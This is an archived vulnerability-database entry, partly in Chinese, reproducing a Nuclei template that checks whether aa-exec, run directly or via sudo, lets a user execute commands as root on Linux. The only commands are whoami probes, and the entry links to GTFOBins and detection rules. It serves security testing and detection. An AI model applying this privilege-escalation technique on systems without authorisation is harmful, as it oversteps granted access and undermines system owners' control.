---
title: 'privesc-aa-exec: aa-exec - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: aa-exec
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-aa-exec.yaml
biupoc_url: https://poc.biu.life/ti/sbtqEJn8jZCpZuk-MjdI6R9IVPNL9NgR7w53q36ioPmhb0FhR7_dV8eft5fwYnXSedaMdw2GQ_EVDooq3sQQpA
references:
- https://gtfobins.org/gtfobins/aa-exec/
- https://pwn.college/privilege-escalation~6d04fe7a/suid/
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
- https://www.qualys.com/2026/03/10/crack-armor.txt
- https://www.hackingarticles.in/linux-privilege-escalation-using-suid-binaries/
- https://gtfobins.org/
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_potential_suid_sgid_exploitation/
---

# privesc-aa-exec: aa-exec - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sbtqEJn8jZCpZuk-MjdI6R9IVPNL9NgR7w53q36ioPmhb0FhR7_dV8eft5fwYnXSedaMdw2GQ_EVDooq3sQQpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：aa-exec
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

aa-exec is used to launch a program confined by the specified profile and or namespace.

## PoC

```yaml
id: privesc-aa-exec

info:
  name: aa-exec - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    aa-exec is used to launch a program confined by the specified profile and or namespace.
  reference:
    - https://gtfobins.github.io/gtfobins/aa-exec/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,aa-exec,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      aa-exec whoami

  - engine:
      - sh
      - bash
    source: |
      sudo aa-exec whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450220543e5f48c8ff6e495768fab616090cb5ce455a847be66d82a542148d01ef6706022100da3830093721b3e99ca6fcd424acfc067b44885012ebd74cba833c7f6aceecef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-aa-exec-aa-exec-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-aa-exec-aa-exec-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-aa-exec.yaml
- https://gtfobins.org/gtfobins/aa-exec/
- https://pwn.college/privilege-escalation~6d04fe7a/suid/
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
- https://www.qualys.com/2026/03/10/crack-armor.txt
- https://www.hackingarticles.in/linux-privilege-escalation-using-suid-binaries/
- https://gtfobins.org/
- https://detection.fyi/elastic/detection-rules/linux/privilege_escalation_potential_suid_sgid_exploitation/
